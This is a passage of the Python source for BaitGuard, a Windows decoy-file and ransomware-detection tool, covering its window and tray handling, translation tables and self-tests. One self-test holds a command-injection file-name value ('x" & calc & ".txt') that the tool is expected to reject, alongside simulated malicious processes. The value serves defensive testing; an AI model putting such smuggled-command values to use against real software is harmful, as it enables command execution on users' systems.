                quiet = ev.get("popup") or (is_alarm and not ev["frozen"] and row["action"] in TOAST_ACTIONS)
                try:
                    if quiet:
                        notify(row)
                    elif is_alarm:  # infos only into the list, no window
                        alert(row)
                except Exception as e:  # the row is in the list anyway; the next alarm must still get a window
                    log(f"Meldefenster fehlgeschlagen: {e!r}")
            if GITHUB_REPO and time.time() - flags.get("upd_checked", 0) >= 86400:
                flags["upd_checked"] = time.time()
                threading.Thread(target=check_update, daemon=True).start()
            if SETTINGS["weekly_report"] and time.time() - checked >= 3600:
                checked = time.time()
                try:
                    if weekly_due(datetime.datetime.now()):
                        with open(LOG, encoding="utf-8", errors="replace") as f:
                            infos, hits = weekly_summary(f, datetime.datetime.now())
                        events.put({"object": "Wochenbericht", "process": "", "pid": 0, "action": "Info",
                                    "what": f"{infos} harmlose Zugriffe geprueft, {hits} Treffer in 7 Tagen"
                                            + (" - Details im Protokoll" if hits else " - alles ruhig"),
                                    "reaction": None, "frozen": False, "alarm": False, "popup": True})
                except OSError as e:
                    log(f"Wochenbericht fehlgeschlagen: {e!r}")

    def is_zoomed():
        f = main.native
        return bool(f and ctypes.windll.user32.IsZoomed(ctypes.c_void_p(f.Handle.ToInt64())))

    def web_visible(on):
        """Switch WebView2 itself visible/invisible. A hidden window alone is not noticed by the page
        (document.hidden stays false) and keeps drawing at full frame rate: measured ~1 CPU core in the tray."""
        try:
            from System import Func, Type
            f = main.native
            if f is not None and f.webview.Visible != on:
                f.Invoke(Func[Type](lambda: setattr(f.webview, "Visible", on)))
        except Exception as e:
            log(f"WebView-Sichtbarkeit setzen fehlgeschlagen: {e!r}")

    parked = {"on": False}

    def hide_main():
        if main.native is None:
            return False
        park(main, True)
        parked["on"] = True

        def settle():  # not in the window thread: evaluate_js waits for it
            if str(main.native.WindowState) == "Minimized":
                main.restore()  # let it repaint large while cloaked, otherwise it is black when opened
            pass_focus(main)
            main.run_js("window.__bgPause = true")
        threading.Thread(target=_safe_thread, args=(settle,), daemon=True).start()
        return False  # close = only hide, protection keeps running

    webview_errors_to_log()
    main = webview.create_window("BaitGuard", html=page, js_api=None, width=1080, height=700, min_size=(900, 560),
                                 hidden=True, frameless=True, easy_drag=False, background_color="#070910")
    expose_api(main)
    resizable_frameless(main)
    main.events.closing += hide_main
    main.events.minimized += lambda: web_visible(False)
    main.events.restored += lambda: web_visible(True)
    main.events.maximized += lambda: web_visible(True)

    def show_main():
        """The cloaked dashboard is fully painted: let the page continue and remove cloaking - there right away, without black."""
        warm_done.wait(8)  # warm-up still running: do not interfere
        f = main.native
        if f is None:
            return
        web_visible(True)
        if not f.Visible:
            main.show()  # emergency: warm-up failed
        if str(f.WindowState) == "Minimized":
            main.restore()
        if parked["on"]:
            try:
                main.run_js("window.__bgPause = false; if (!busy) refresh().catch(() => {})")
            except Exception:
                pass
            time.sleep(0.1)  # let the background compute one more frame, otherwise it jumps visibly
            park(main, False)
            parked["on"] = False
        ctypes.windll.user32.SetForegroundWindow(ctypes.c_void_p(f.Handle.ToInt64()))

    warm_done = threading.Event()

    def warm_up():
        """At startup paint once cloaked (invisible, without focus, without taskbar button) in its place:
        otherwise the dashboard loads in front of the user's eyes on the very first open."""
        try:
            if not main.events.loaded.wait(15):
                # page never loaded: every further window call would wait another 20 s for nothing
                log("Fenster laedt nicht (WebView2) - Schutz laeuft trotzdem")
                if not main.events.shown.is_set():  # window thread itself stuck, not only WebView2
                    log("Fenster wurde gar nicht erstellt")
                return
            f = main.native
            _cloak(main, True)
            u = ctypes.windll.user32
            main.move((u.GetSystemMetrics(0) - f.Width) // 2, (u.GetSystemMetrics(1) - f.Height) // 2)
            show_inactive(main)
            park(main, True)  # only after showing: Windows recreates the taskbar button when showing
            parked["on"] = True
            main.evaluate_js("window.__painted = 0; requestAnimationFrame(() => requestAnimationFrame(() => { window.__painted = 1; }))")
            for _ in range(120):
                if main.evaluate_js("window.__painted") == 1:
                    break
                time.sleep(0.025)
            time.sleep(0.8)  # cloaked, WebView2 paints slower: measured 0.7 s to the finished image
            main.run_js("window.__bgPause = true")
        except Exception as e:
            log(f"Aufwaermen des Fensters fehlgeschlagen: {e!r}")
        finally:
            warm_done.set()
            t0 = psutil.Process().create_time()
            log(f"Startzeit: Schutz aktiv nach {t_guard - t0:.1f} s, Dashboard bereit nach {time.time() - t0:.1f} s")

    # window lives hidden in the tray (arrow ^ bottom right)
    tray = make_tray(show_main, lambda: FROZEN or set_alarm(False), quit_app)  # frozen program: shield stays red
    tray.run_detached()
    log(f"Gestartet, {len(state)} Koeder")
    threading.Thread(target=pump, daemon=True).start()
    threading.Thread(target=warm_up, daemon=True).start()

    def show_requests():
        """--show: show the window at startup (setup, Start menu) and later on request of a second instance.
        Without --show (autostart, per-minute task) BaitGuard stays silent in the tray."""
        if "--show" in sys.argv or new_version:
            k32.SetEvent(show_ev)
        while show_ev and not STOPPING.is_set():
            if k32.WaitForSingleObject(show_ev, 1000) == 0:
                warm_done.wait(60)  # first start: otherwise the warm-up pushes the window away again afterwards
                show_main()
    threading.Thread(target=_safe_thread, args=(show_requests,), daemon=True).start()
    unlink_profile_junctions()
    kill_orphan_webviews()
    webview.start(private_mode=True, storage_path=WEBVIEW_DIR)


def kill_orphan_webviews():
    """A killed BaitGuard leaves its WebView2 processes behind for a few seconds. They lock the profile folder,
    and the new window then does not load at all (seen when BaitGuard was killed again and again)."""
    import psutil
    own, upd = os.path.normcase(WEBVIEW_DIR) + "\\", os.path.normcase(WEBVIEW_DIR + "-updater")
    for p in psutil.process_iter(["name"]):
        if (p.info["name"] or "").lower() != "msedgewebview2.exe":
            continue
        try:
            cmd = os.path.normcase(" ".join(p.cmdline()))
            if own in cmd and upd not in cmd:
                p.kill()
        except psutil.Error:
            pass


def shield_icon(alarm):
    """Green shield with check mark = all quiet, red shield with X = a bait was touched."""
    from PIL import Image, ImageDraw
    img = Image.new("RGBA", (64, 64), (0, 0, 0, 0))
    d = ImageDraw.Draw(img)
    d.polygon([(32, 4), (58, 14), (54, 40), (32, 60), (10, 40), (6, 14)], fill=RED if alarm else GREEN)
    if alarm:
        d.line([(21, 19), (43, 41)], fill="white", width=7)
        d.line([(43, 19), (21, 41)], fill="white", width=7)
    else:
        d.line([(20, 32), (29, 41), (45, 23)], fill=BG, width=6)
    return img


# Tray menu (0-2), tooltip (3-4), message window title, hint in the notification, update answer
TRAY_TEXT = {"de": ("BaitGuard oeffnen", "Alarm zuruecksetzen", "Schutz beenden", "BaitGuard - Schutz aktiv",
                    "BaitGuard - ZUGRIFF AUF KOEDER ERKANNT!", "Verdaechtiger Zugriff", "im Dashboard: Immer erlauben",
                    "Keine neuere Version gefunden"),
             "en": ("Open BaitGuard", "Reset alarm", "Stop protection", "BaitGuard - protection active",
                    "BaitGuard - BAIT ACCESS DETECTED!", "Suspicious access", "dashboard: Always allow", "No newer version found"),
             "es": ("Abrir BaitGuard", "Restablecer alarma", "Detener protección", "BaitGuard - protección activa",
                    "BaitGuard - ¡ACCESO A CEBO DETECTADO!", "Acceso sospechoso", "panel: Permitir siempre",
                    "No hay una versión más nueva"),
             "fr": ("Ouvrir BaitGuard", "Réinitialiser l'alarme", "Arrêter la protection", "BaitGuard - protection active",
                    "BaitGuard - ACCÈS À UN APPÂT DÉTECTÉ !", "Accès suspect", "tableau de bord : Toujours autoriser",
                    "Aucune version plus récente"),
             "it": ("Apri BaitGuard", "Azzera allarme", "Interrompi protezione", "BaitGuard - protezione attiva",
                    "BaitGuard - ACCESSO A UN'ESCA RILEVATO!", "Accesso sospetto", "dashboard: Consenti sempre",
                    "Nessuna versione più recente"),
             "nl": ("BaitGuard openen", "Alarm resetten", "Bescherming stoppen", "BaitGuard - bescherming actief",
                    "BaitGuard - TOEGANG TOT LOKAAS GEDETECTEERD!", "Verdachte toegang", "dashboard: Altijd toestaan",
                    "Geen nieuwere versie gevonden"),
             "pt": ("Abrir BaitGuard", "Redefinir alarme", "Parar proteção", "BaitGuard - proteção ativa",
                    "BaitGuard - ACESSO A ISCA DETECTADO!", "Acesso suspeito", "painel: Permitir sempre",
                    "Nenhuma versão mais recente"),
             "pl": ("Otwórz BaitGuard", "Resetuj alarm", "Zatrzymaj ochronę", "BaitGuard - ochrona aktywna",
                    "BaitGuard - WYKRYTO DOSTĘP DO PRZYNĘTY!", "Podejrzany dostęp", "panel: Zawsze zezwalaj",
                    "Brak nowszej wersji"),
             "tr": ("BaitGuard'ı aç", "Alarmı sıfırla", "Korumayı durdur", "BaitGuard - koruma etkin",
                    "BaitGuard - YEM DOSYASINA ERİŞİM ALGILANDI!", "Şüpheli erişim", "panel: Her zaman izin ver",
                    "Daha yeni sürüm yok"),
             "ru": ("Открыть BaitGuard", "Сбросить тревогу", "Остановить защиту", "BaitGuard - защита активна",
                    "BaitGuard - ОБНАРУЖЕН ДОСТУП К ПРИМАНКЕ!", "Подозрительный доступ", "панель: Всегда разрешать",
                    "Новой версии нет")}


def make_tray(on_open, on_reset, on_quit):
    import pystray
    t = lambda i: lambda item: TRAY_TEXT[cur_lang()][i]  # text new on every open: follows the language switch
    menu = pystray.Menu(pystray.MenuItem(t(0), lambda: on_open(), default=True),
                        pystray.MenuItem(t(1), lambda: on_reset()),
                        pystray.MenuItem(t(2), lambda: on_quit()))
    return pystray.Icon("BaitGuard", shield_icon(False), TRAY_TEXT[cur_lang()][3], menu)


# ---------------------------------------------------------------- self-test

I18N_SKIP = {  # definitions whose German texts are never shown as BaitGuard text
    "FAKE_PASSWORDS", "BAIT_KINDS", "bait_specs",  # bait contents/names: decoys stay as they are
    "EN", "EVENT_KEYS", "EVENT_TEXT", "MORE_TEXT", "MSG_TEXT", "TRAY_TEXT", "UPDATER_TEXT", "UPDATER_BTN", "UPDATER_HTML",
    "WEEKLY_HITS", "TOAST_ACTIONS", "alert_kind",  # matched against the German log, never shown
    "FW_PREFIX",  # firewall rule name: renaming would orphan existing rules
    "I18N_SKIP", "GERMAN_WORDS", "I18N_SHARED", "FALSE_FRIENDS", "ENGLISH_WORDS", "i18n_selftest", "selftest"}
GERMAN_WORDS = {"und", "nicht", "wurde", "ist", "hat", "fuer", "ueber", "beim", "vom", "aus", "mit", "kein", "keine",
                "Köder", "Koeder", "eingefroren", "beendet", "gestartet", "abgebrochen", "entfernt", "gespeichert",
                "fehlgeschlagen", "Fehler", "Sprache", "Fenster", "Datei", "Ordner", "Programm"}
I18N_SHARED = {"Windows", "Defender", "BaitGuard", "PowerShell", "Explorer", "Sysmon", "Internet", "Info", "INFO", "Update",
               "Updater", "Autostart", "Junction", "Code", "Test", "Ransomware", "Cookies", "ClickFix", "Offline", "Scan",
               "Admin", "auditpol", "Handler", "Dashboard", "Status", "Details", "Manipulation", "blind", "WebView", "Bitcoin",
               "Version", "Start", "Instanz", "public"}
FALSE_FRIENDS = {"nl": {"rechten", "starten", "scannen", "echte", "alles", "regel", "minuten"},  # same word, own language
                 "fr": {"liste", "adresse", "manipulation"}}
ENGLISH_WORDS = {"the", "and", "with", "from", "failed", "could", "been", "removed", "started", "found", "only", "frozen",
                 "killed", "blocked", "quarantined", "not", "yourself", "again", "already", "allowed", "missing", "window"}


def i18n_selftest():
    """Every text BaitGuard can show or log, in every language: complete tables, no German left, no English fallback.
    The texts come from the source itself (every string/f-string that looks German), so a new log line without
    translation fails here."""
    import ast
    langs = [l for l in LANGS if l not in ("auto", "de")]
    for lang in langs:
        own = dict(EN) if lang == "en" else {**EVENT_TEXT[lang], **ACCESS_I18N[lang], **MORE_I18N[lang]}
        missing = [k for k, _ in EN if k not in own]
        assert not missing, (lang, missing[:5])
        for k, v in own.items():  # a translation keeps every variable part
            assert sorted(re.findall(r"\{\d\}", k)) == sorted(re.findall(r"\{\d\}", v)), (lang, k, v)
    words = lambda t: {w.lower() for w in re.findall(r"[^\W\d_]+", t)}
    # German vocabulary = words of the German texts that are not also English (a few keys are English already)
    vocab = {w for k, _ in EN for w in words(re.sub(r"\{\d\}", "", k)) if len(w) >= 4}
    vocab -= {w for _, v in EN for w in words(v)} | {w.lower() for w in I18N_SHARED}
    vocab |= {w.lower() for w in GERMAN_WORDS}

    def german_left(t, lang):
        return sorted(words(t) & vocab - FALSE_FRIENDS.get(lang, set())) or (lang != "tr" and re.findall(r"[äöüßÄÖÜ]", t))

    src = os.path.join(os.path.dirname(os.path.abspath(__file__)), "baitguard.py")
    if not os.path.isfile(src):  # built .exe: no source to scan
        return
    tree = ast.parse(open(src, encoding="utf-8").read())
    skip = set()
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.ClassDef)) and node.name in I18N_SKIP or (
                isinstance(node, ast.Assign) and any(isinstance(t, ast.Name) and t.id in I18N_SKIP for t in node.targets)) or (
                isinstance(node, ast.For) and node in tree.body):  # the ACCESS_I18N table loop
            skip |= {id(n) for n in ast.walk(node)}
        if isinstance(node, (ast.Module, ast.FunctionDef, ast.ClassDef)) and node.body and isinstance(node.body[0], ast.Expr) \
                and isinstance(node.body[0].value, ast.Constant):
            skip.add(id(node.body[0].value))  # docstring
        if isinstance(node, ast.JoinedStr):
            skip |= {id(v) for v in node.values}  # parts of an f-string: checked as a whole
            skip |= {id(n) for v in node.values if isinstance(v, ast.FormattedValue) and v.format_spec
                     for n in ast.walk(v.format_spec)}

    def render(n):  # variable parts get neutral sample values
        if isinstance(n, ast.Constant):
            return n.value
        return "".join(v.value if isinstance(v, ast.Constant) else
                       samples.get(ast.unparse(v.value), "X7") for v in n.values)
    samples = {"mode": "public", "path[len(TASKS_DIR):]": "\Microsoft\X7"}
    # every text that is written to the log or shown as an event, whatever its words ...
    def text_parts(n):  # the strings an argument is made of (not dict keys, indexes or arguments of inner calls)
        if isinstance(n, (ast.Constant, ast.JoinedStr)):
            yield n
        elif isinstance(n, (ast.BinOp, ast.IfExp, ast.BoolOp)):
            for c in ast.iter_child_nodes(n):
                yield from text_parts(c)
    shown = {id(p) for n in ast.walk(tree) if isinstance(n, ast.Call) and getattr(n.func, "id", getattr(n.func, "attr", ""))
             in ("log", "note", "report", "_act", "msgbox") for a in n.args for p in text_parts(a)}
    texts = {render(n) for n in ast.walk(tree) if id(n) not in skip and (
        isinstance(n, ast.JoinedStr) or isinstance(n, ast.Constant) and isinstance(n.value, str))
        and (id(n) in shown or words(render(n)) & vocab or re.search(r"[äöüß]", render(n)))}  # ... and any German text
    texts = sorted(t for t in texts if not re.fullmatch(r"[a-z]+_[a-z_]+", t))  # say() keys are identifiers
    assert len(texts) > 150, len(texts)  # sanity: the scan really found the log/event templates
    keep = {w.lower() for w in I18N_SHARED} | {"x7", "microsoft", "baitguard", "pid", "exe", "original", "dialog", "hosts"}
    bad = []
    for t in texts:
        for lang in langs:
            out = translate(t, lang)
            # no word of the German text may survive (a German word that is new to the tables is caught here too)
            left = {w for w in words(t) & words(out) if len(w) >= 4 and w not in keep}
            left -= FALSE_FRIENDS.get(lang, set())
            if german_left(out, lang) or left:
                bad.append((lang, t, out, german_left(out, lang) or sorted(left)))
            elif lang != "en" and words(out) & ENGLISH_WORDS - ({"not"} if lang == "nl" else set()):
                bad.append((lang, t, out, sorted(words(out) & ENGLISH_WORDS)))
    assert not bad, "untranslated:\n" + "\n".join(map(repr, bad[:15])) + f"\n... {len(bad)} in total"


def selftest():
    i18n_selftest()
    globals()["LOG"] =os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest.log")  # test entries never into the real log
    # B53-1: log lines from parallel threads must all arrive
    try:
        os.remove(globals()["LOG"])
    except OSError:
        pass
    ts = [threading.Thread(target=lambda: [log(f"t {i}") for i in range(200)]) for _ in range(8)]
    [t.start() for t in ts]
    [t.join(60) for t in ts]
    with open(globals()["LOG"], encoding="utf-8") as f:
        assert sum(1 for _ in f) == 1600, "log lines lost"
    # A54-1: log_summary holds the mutex and calls log() while another thread logs: no 2 s lock-order stall
    def holder():
        with log_mutex():
            time.sleep(0.3)
            log("summary")
    t0 = time.time()
    th = threading.Thread(target=holder)
    th.start()
    time.sleep(0.1)
    log("other")
    th.join(10)
    assert time.time() - t0 < 1.5, "lock order stall %.1f s" % (time.time() - t0)
    load_settings({"reaction": "boom", "full_scan_days": 99, "block_internet": "ja", "guard_dns": False, "x": 1})
    assert SETTINGS["reaction"] == "freeze" and SETTINGS["full_scan_days"] == 30  # broken values -> default
    assert SETTINGS["block_internet"] is True and SETTINGS["guard_dns"] is False and "x" not in SETTINGS
    load_settings({"reaction": "warn"})
    _w = Watcher(queue.Queue())
    _w._act({"process": "C:\\Temp\\evil.exe", "pid": 0x7777, "object": "x", "mask": 1, "time": None}, "gelesen", True)
    assert _w.q.get()["action"] == "nur gewarnt (Einstellung)"  # warn = freeze nothing
    assert full_scan_due(datetime.datetime(2026, 1, 1), datetime.datetime(2026, 1, 9), 7)
    assert not full_scan_due(datetime.datetime(2026, 1, 1), datetime.datetime(2026, 1, 9))
    load_settings({})
    assert SETTINGS["weekly_report"] is False  # weekly report only on request
    assert SETTINGS["language"] == "auto" and cur_lang() == ui_lang()
    load_settings({"language": "en"})
    assert cur_lang() == "en"
    load_settings({"language": "fr"})
    assert cur_lang() == "fr"
    load_settings({"language": "xx"})
    assert SETTINGS["language"] == "auto"  # unknown -> automatic
    assert set(TRAY_TEXT) == set(LANGS[1:]) == set(EVENT_TEXT) | {"de", "en"} == set(WIN_LANG.values())
    assert set(MSG_TEXT) == set(WIN_LANG.values()) and all(len(v) == len(MSG_KEYS) for v in MSG_TEXT.values())
    assert all(len(t) == 8 for t in TRAY_TEXT.values())
    _en_keys = [d for d, _ in EN]
    for _lang, _tab in EVENT_TEXT.items():
        assert len(_tab) == len(EVENT_KEYS) and set(_tab) <= set(_en_keys), _lang
        for _de, _txt in _tab.items():  # every text comes out exactly like this (no overlap with other entries)
            assert translate(_de, _lang) == _txt, (_lang, _de, translate(_de, _lang))
    assert translate("EINGEFROREN + Internet gesperrt", "es") == "CONGELADO + Internet bloqueado"
    assert translate("Virensuche wurde ausgeschaltet", "pl") == "Skanowanie antywirusowe wyłączono"
    for _lang, _tab in MORE_I18N.items():
        for _de, _txt in _tab.items():  # templates too: {0} stays {0}
            assert translate(_de, _lang) == _txt, (_lang, _de, translate(_de, _lang))
    assert translate(r"C:\Users\x\Autostart\Info\a.lnk", "ru") == r"C:\Users\x\Autostart\Info\a.lnk"  # paths stay
    assert translate("Info: Zwischenablage-Pruefung fehlgeschlagen: OSError()", "ru") == "Инфо: Ошибка проверки буфера обмена: OSError()"
    load_settings({})
    # custom baits
    import tempfile
    _prof = tempfile.mkdtemp()
    _sub = os.path.join(_prof, "Desktop")
    os.makedirs(_sub)
    assert custom_bait_problem(_sub, "Bank.csv", "bank", 0, _prof) == ""
    assert custom_bait_problem(_sub, "Bank.csv", "bank", MAX_CUSTOM, _prof) == "limit"
    assert custom_bait_problem(_sub, "Bank.csv", "boom", 0, _prof) == "name"
    for _bad in ("..\\x.txt", "a/b.txt", "x.txt:ads", "bild.jpg", "CON.txt", "x.txt.", "", "x" * 81 + ".txt"):
        assert custom_bait_problem(_sub, _bad, "bank", 0, _prof) == "name", _bad
    assert custom_bait_problem(tempfile.gettempdir(), "x.txt", "bank", 0, _prof) == "folder"  # outside
    assert custom_bait_problem(_prof + "\\OneDrive", "x.txt", "bank", 0, _prof) == "folder"
    open(os.path.join(_sub, "echt.txt"), "w").close()
    assert custom_bait_problem(_sub, "echt.txt", "bank", 0, _prof) == "exists"  # never overwrite a real file
    shutil.rmtree(_prof)
    assert custom_bait_problem(os.path.join(_sub, *["y" * 40] * 5), "a.txt", "bank", 0, _prof) == "folder"  # too long/missing
    _j = os.path.join(_prof, "j.json")
    save_json(_j, [1])
    save_json(_j, [2])
    assert load_json(_j, None) == [2] and not os.path.exists(_j + ".tmp")
    _c = bait_chain(os.path.join(_sub, "a", "b.txt"), None)
    assert bait_chain("C:\\p\\Electrum\\w\\f", "C:\\p\\Electrum")[-1] == "C:\\p\\Electrum"
    assert _c[:2] == [os.path.join(_sub, "a", "b.txt"), os.path.join(_sub, "a")]
    assert bait_kind("C:\\x\\Desktop\\wallet-seed.txt") == "seed" and bait_kind("C:\\x\\Login Data") is None
    globals()["CUSTOM"] = os.path.join(os.environ.get("TEMP", "."), "bg_custom_test.json")
    _home = os.environ["USERPROFILE"]
    save_json(CUSTOM, [{"path": os.path.join(_home, 'a.txt'), "kind": "seed"},
                       {"path": os.path.join(_home, 'x" & calc & ".txt'), "kind": "seed"},  # injection
                       {"path": os.path.join(_home, 'b.exe'), "kind": "seed"},               # wrong extension
                       {"path": "C:\\Windows\\evil.txt", "kind": "seed"}])                # outside profile
    assert [os.path.basename(c["path"]) for c in custom_baits()] == ["a.txt"], custom_baits()
    os.remove(CUSTOM)
    globals()["CUSTOM"] = os.path.join(globals()["APP_DIR"], "custom_baits.json")
    assert all(isinstance(f(), bytes) and len(f()) > 20 for _, f in BAIT_KINDS.values())
    # ransomware behavior
    assert ransom_hit("C:\\Users\\x\\Documents\\Steuer.docx.locked", 11)
    assert ransom_hit("C:\\Users\\x\\OneDrive\\Bilder\\Urlaub.jpg", 26)
    assert not ransom_hit("C:\\Users\\x\\Documents\\neu.docx", 11)  # normal save
    assert not ransom_hit("C:\\Users\\x\\Desktop\\film.mp4.crdownload", 11)  # browser download
    _rt = tempfile.mkdtemp()
    try:
        _roots = [os.path.normcase(_rt) + "\\"]
        for _old, _new, _want in (("a.docx", "a.docx.locked", True), ("b.xlsx", "b.encrypted", True),
                                  ("c.docx", "c.pdf", False), ("d.docx", None, False), ("e.docx", "e.docx.crdownload", False)):
            _o = os.path.join(_rt, _old)
            open(_o, "w").close()
            if _new:
                os.rename(_o, os.path.join(_rt, _new))
            else:
                os.remove(_o)
            assert rename_hit(_o, _roots) == _want, (_old, _new)
        open(os.path.join(_rt, "f.docx"), "w").close()
        assert not rename_hit(os.path.join(_rt, "f.docx"), _roots)  # still there (Word save)
        for _keep in ("report.xml", "report.pdf.xmp", "report.json"):  # sidecar stays when the document is deleted
            open(os.path.join(_rt, _keep), "w").close()
        assert not rename_hit(os.path.join(_rt, "report.pdf"), _roots)
        assert known_ext(".xml") and known_ext(".md") and not known_ext(".locked") and not known_ext(".encrypted")
        open(os.path.join(_rt, "g.docx.webp"), "w").close()  # ransom ending that is also a known type
        assert rename_hit(os.path.join(_rt, "g.docx"), _roots)
        open(os.path.join(_rt, "i.docx.zip"), "w").close()  # appended archive/document ending
        assert rename_hit(os.path.join(_rt, "i.docx"), _roots)
        open(os.path.join(_rt, "h.webp"), "w").close()  # converted copy next to deleted original
        assert not rename_hit(os.path.join(_rt, "h.docx"), _roots)
        assert not rename_hit("C:\\Elsewhere\\a.docx", _roots)
    finally:
        shutil.rmtree(_rt, ignore_errors=True)
    assert not ransom_hit("C:\\Users\\x\\AppData\\Local\\Temp\\a.docx.x", 11)  # not a user folder
    assert not ransom_hit("C:\\Users\\x\\Documents\\a.zip.7z", 11)  # archive in archive
    _rw = Watcher(queue.Queue())
    _rev = {"process": "C:\\Temp\\crypt.exe", "pid": 0x7778, "object": "", "mask": 0, "time": None,
            "id": 26, "data": {}}
    load_settings({"reaction": "warn"})
    for _i in range(RANSOM_LIMIT - 1):
        _rw._ransom(dict(_rev, data={"TargetFilename": f"C:\\Users\\x\\Documents\\f{_i}.docx"}), True)
    assert _rw.q.empty()
    _rw._ransom(dict(_rev, data={"TargetFilename": "C:\\Users\\x\\Documents\\last.docx"}), True)
    assert "Ransomware" in _rw.q.get()["what"]
    load_settings({})
    assert version_tuple("v1.2.10") > version_tuple("1.2.9") and version_tuple("") == ()
    assert to_en("EINGEFROREN + Internet gesperrt") == "FROZEN + internet blocked" and to_en("xyz") == "xyz"
    for _de, _en in EN:
        assert to_en(_de) == _en, (_de, to_en(_de))
    assert to_en("Echtzeitschutz wurde AUSGESCHALTET (wenn du es nicht warst: Angriff!)").startswith("Real-time")
    assert "Manipulation" not in to_en("Manipulationsschutz hat einen Versuch blockiert, Defender abzuschalten")
    # Quarantine: never Windows/Program Files/script programs
    assert not quarantine_ok("C:\\Windows\\System32\\cmd.exe") and not quarantine_ok("")
    assert not quarantine_ok(os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "x.exe"))
    globals()["QUARANTINE_DIR"] = os.path.join(os.environ.get("TEMP", "."), "bg_selftest_quarantine")
    globals()["QUARANTINE"] = QUARANTINE_DIR + ".json"
    _bad = os.path.join(os.environ.get("TEMP", "."), "bg_selftest_evil.exe")
    with open(_bad, "wb") as f:
        f.write(b"MZ boese " + os.urandom(8))
    assert quarantine_ok(_bad)
    # "Immer erlauben" only for real program files, never script hosts, Windows programs or BaitGuard
    assert can_allow(_bad) and not can_allow(_bad + ".txt") and not can_allow(OWN_EXE)
    assert not can_allow(os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), "System32", "esentutl.exe"))
    assert not can_allow(sys.executable)  # python.exe
    _dest = quarantine_file(_bad)
    assert _dest and not os.path.exists(_bad) and os.path.isfile(_dest)
    _qid = os.path.basename(_dest).split(".")[0]
    assert restore_file("../../x") == "nicht gefunden" and restore_file(_qid) == "" and os.path.isfile(_bad)
    _dest = quarantine_file(_bad)
    assert delete_quarantined(_qid) == "" and not os.path.exists(_dest) and load_json(QUARANTINE, None) == []
    shutil.rmtree(QUARANTINE_DIR, ignore_errors=True)
    os.remove(QUARANTINE)
    globals()["ALLOWED"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_allowed.json")
    _app = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_app.exe")
    with open(_app, "wb") as f:
        f.write(b"MZ echt")
    save_json(ALLOWED, [])
    assert not is_allowed(_app)
    allow_program(_app)
    allow_program(_app)  # allowing twice = one entry
    assert is_allowed(_app) and is_allowed(_app.upper()) and len(load_json(ALLOWED, [])) == 1
    time.sleep(0.05)
    with open(_app, "wb") as f:
        f.write(b"MZ boese")  # replaced -> permission no longer applies
    assert not is_allowed(_app) and not is_allowed("") and not is_allowed(_app, {"kaputt": 1})
    unallow_program(_app)
    assert load_json(ALLOWED, None) == []
    os.remove(_app)
    os.remove(ALLOWED)
    # A foreign change to settings is written back; our own (save_json) is not
    _sf = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_settings.json")
    save_json(_sf, {"reaction": "freeze"})
    assert check_foreign_edits([_sf]) == []
    with open(_sf, "w", encoding="utf-8") as f:
        f.write('{"reaction": "warn"}')
    assert check_foreign_edits([_sf]) == [os.path.basename(_sf)] and load_json(_sf, {}) == {"reaction": "freeze"}
    os.remove(_sf)
    # System paths do not come from (user-settable) environment variables
    _old = os.environ["ProgramData"]
    os.environ["ProgramData"] = os.path.join(os.environ["TEMP"], "evil")
    _harden_environment()
    assert os.environ["ProgramData"] == _old and os.path.basename(SYSTEM32).lower() == "system32"
    _now = datetime.datetime(2026, 3, 10, 12, 0, 0)
    assert weekly_summary(["2026-03-09 10:00:00  Info: chrome liest Chrome (erlaubt)",
                           "2026-03-09 11:00:00  EINGEFROREN: C:\\evil.exe (PID 5) hat x gelesen",
                           "2026-03-01 11:00:00  EINGEFROREN: alt, zaehlt nicht", "kaputt"], _now) == (1, 1)
    globals()["WEEKLY"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_weekly.txt")
    if os.path.exists(WEEKLY):
        os.remove(WEEKLY)
    assert not weekly_due(_now) and not weekly_due(_now + datetime.timedelta(days=6))
    assert weekly_due(_now + datetime.timedelta(days=7)) and not weekly_due(_now + datetime.timedelta(days=8))
    os.remove(WEEKLY)
    _html = open(UI_FILE, encoding="utf-8").read()
    assert _html.count("innerHTML") == 1, "Ereignistexte nur per textContent (Malware-Namen nie als HTML)"
    assert ui_lang() in ("de", "en")
    globals()["LAST_SEEN"] = os.path.join(os.environ.get("TEMP", "."), "baitguard_selftest_last_seen.txt")
    import psutil as _ps
    _c = subprocess.Popen('cmd /c ping -n 30 127.0.0.1 >nul', creationflags=subprocess.CREATE_NO_WINDOW)
    time.sleep(0.5)
    _p = _ps.Process(_c.pid)
    _p.suspend()
    _orig = {t.id for t in _p.threads()}
    assert not thawed(_p, _orig) and _p.status() == _ps.STATUS_STOPPED  # suspended stays suspended
    _p.resume()
    assert thawed(_p, _orig)  # resumed from outside = detected
    _p.kill()
    import win32security
    acl = win32security.ACL()  # check SACL search without admin rights (in memory only)
    acl.AddAuditAccessAceEx(win32security.ACL_REVISION_DS, 0, READ_DATA, _sids()[0], True, False)
    assert _store_ace(acl) == 0 and _store_ace(None) is None
    assert defender_scan("gibt-es-nicht-4711.dll") is None  # error code 2 must never mean "malware"
    if os.path.isfile(MPCMDRUN):
        assert defender_scan("msv1_0.dll") is False  # relative name -> System32, clean
    import tempfile
    import psutil
    global APP_DIR, LOG
    APP_DIR = tempfile.mkdtemp()  # do not write the test log into the real data folder
    LOG = os.path.join(APP_DIR, "events.log")
    assert describe_mask(0x2) == "veraendert/ueberschrieben" and describe_mask(0x3) == "gelesen"
    # Launcher (dropper) is found, frozen and resumed along; the chain ends at our own process
    drop = subprocess.Popen([sys.executable, "-c", "import subprocess,sys,time;"
                             "subprocess.Popen([sys.executable,'-c','import time;time.sleep(30)']);time.sleep(30)"])
    def until(fn, t=20):
        end = time.time() + t
        while time.time() < end:
            if r := fn():
                return r
            time.sleep(0.1)
        raise AssertionError(fn)
    dk = until(lambda: psutil.Process(drop.pid).children(recursive=True))[-1]
    chain = [d for d, _ in droppers(dk.pid, os.getpid())]
    assert drop.pid in chain and os.getpid() not in chain, chain
    assert freeze(dk.pid) == "EINGEFROREN" and all(freeze(d) == "EINGEFROREN" for d in chain)
    DROPPERS[dk.pid] = chain
    resume_tree(dk.pid)
    assert psutil.Process(drop.pid).status() != psutil.STATUS_STOPPED and not DROPPERS and drop.pid not in FROZEN
    kill_tree(drop.pid)
